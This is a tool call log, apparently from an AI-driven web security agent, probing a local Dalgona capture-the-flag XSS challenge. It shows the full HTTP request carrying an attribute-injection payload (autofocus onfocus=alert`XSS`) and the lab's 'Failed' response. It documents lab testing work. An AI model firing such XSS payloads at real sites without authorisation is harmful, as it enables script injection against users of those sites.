# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_unquoted_attr_injection_
- **Call ID**: 3EL541e0l8bDvOT6rTZF233K8rc

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
query-params: name=x autofocus onfocus=alert`XSS` type=text
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (228 bytes):
GET /page?name=x+autofocus+onfocus%3Dalert%60XSS%60+type%3Dtext HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 159ns, connect: 459.524µs, server: 163.226459ms, total: 164.809083ms
[info] response: HTTP/1.0 200 OK (body size: 948)
[info] request packet [size:228] saved to /home/djx/yakit-projects/temp/http-request-1809950229.txt
[info] response packet [size:1103] saved to /home/djx/yakit-projects/temp/http-response-2580085960.txt
[info] response packet (1103 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:06:54 GMT
Content-Length: 948


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    x autofocus onfocus=alert`XSS` type=text
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     x autofocus onfocus=alert`XSS` type=text
                                                      ^~~~         
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
